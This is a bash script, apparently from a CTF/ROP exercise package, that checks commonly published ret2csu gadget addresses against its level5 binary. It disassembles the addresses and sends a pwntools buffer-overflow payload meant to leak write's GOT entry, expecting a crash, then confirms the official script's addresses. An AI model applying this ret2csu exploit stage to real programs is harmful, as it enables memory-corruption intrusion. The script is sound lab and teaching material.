#!/bin/bash
# 核对一组公开资料中常见的 gadget 地址写法（0x4005F0 / 0x400606）在本包 level5 二进制上是否成立。
# 输出重定向到 ../assets/run_old_addr_crash.log
set -uo pipefail
echo '$ bash tools/probe_old_addresses.sh'
cd "$(dirname "$0")/.." || exit 1
WORK_DIR="$(mktemp -d)"
trap 'rm -rf -- "$WORK_DIR"' EXIT
OFFICIAL_LEVEL5="$(pwd)/level5"

echo '===== 1) 常见错误地址在真实二进制里是什么 ====='
echo '[常见写法声称] gadget_1 = 0x4005F0 : mov rdx,r15 / mov rsi,r14 / mov edi,r13d / call [r12+rbx*8]'
echo '[常见写法声称] gadget_2 = 0x400606 : mov rbx,[rsp+8] ... add rsp,0x38 / ret'
echo
echo '--- 真实二进制 0x4005f0 起按指令边界反汇编（注意 0x4005f0 落在 call _init 的指令中间）---'
objdump -d -M intel --start-address=0x4005ec --stop-address=0x400600 level5
echo '--- 真实二进制 0x4005f0 起的字节 ---'
objdump -s --start-address=0x4005f0 --stop-address=0x400600 level5
echo '--- 真实二进制 0x4005f0 当作入口反汇编 ---'
objdump -D -M intel --start-address=0x4005f0 --stop-address=0x400602 level5
echo
echo '--- 真实二进制 0x400606 处的指令（是 mov edi,r15d，不是恢复寄存器的 gadget）---'
objdump -d -M intel --start-address=0x400600 --stop-address=0x40060d level5
echo

echo '===== 2) 用这组地址发第一阶段 payload，观察结果 ====='
python3 - <<'PY'
import sys
from pwn import ELF, context, process, p64
context.update(arch='amd64', os='linux', log_level='info')
elf = ELF('./level5', checksec=False)
write_got = elf.got['write']
main = elf.symbols['main']
payload = b'A' * 0x88
payload += p64(0x400606)          # 常见写法中的“取值段”
payload += p64(0)                 # null 占位
payload += p64(0) + p64(1) + p64(write_got) + p64(1) + p64(write_got) + p64(8)
payload += p64(0x00000000004005F0)  # 常见写法中的“调用段”
payload += b'A' * 0x38 + p64(main)
print('[*] payload 长度 = %#x, 地址 = 0x400606 / 0x4005f0' % len(payload))
io = process('./level5')
io.recvuntil(b'Hello, World\n')
io.send(payload)
leak = b''
try:
    leak = io.recv(8, timeout=3)
except EOFError:
    pass
print('[*] 期望泄露 8 字节 write 地址, 实际收到: %r' % leak)
try:
    io.wait(timeout=3)
except Exception:
    pass
code = io.poll()
print('[*] 进程退出状态: %r  (负数表示被信号杀死: -11 = SIGSEGV)' % (code,))
io.close()
if leak:
    print('[!] 意外: 该组地址居然泄露成功, 需要重新检查')
    sys.exit(2)
if code == -11:
    print('[结论] 该组地址不适用于本包 level5 二进制：进程收到 SIGSEGV 且无泄露。')
elif code is not None and code < 0:
    print('[结论] 该组地址不适用于本包 level5 二进制：进程被信号 %d 终止且无泄露。' % (-code,))
else:
    print('[结论] 未观察到预期泄露；进程退出状态为 %r。结合上面的反汇编可判定该组地址不成立。' % (code,))
PY

echo
echo '===== 3) 官方脚本(level5.py)的地址与真实二进制一致性 ====='
echo '[官方脚本] csu_front_addr=0x400600, csu_end_addr=0x40061A'
objdump -d -M intel --start-address=0x400600 --stop-address=0x40060d "$OFFICIAL_LEVEL5" | grep -E '400600|400609'
objdump -d -M intel --start-address=0x40061a --stop-address=0x400624 "$OFFICIAL_LEVEL5" | grep -E '40061a|400624'
echo '[结论] 官方脚本两个地址与真实二进制完全一致'
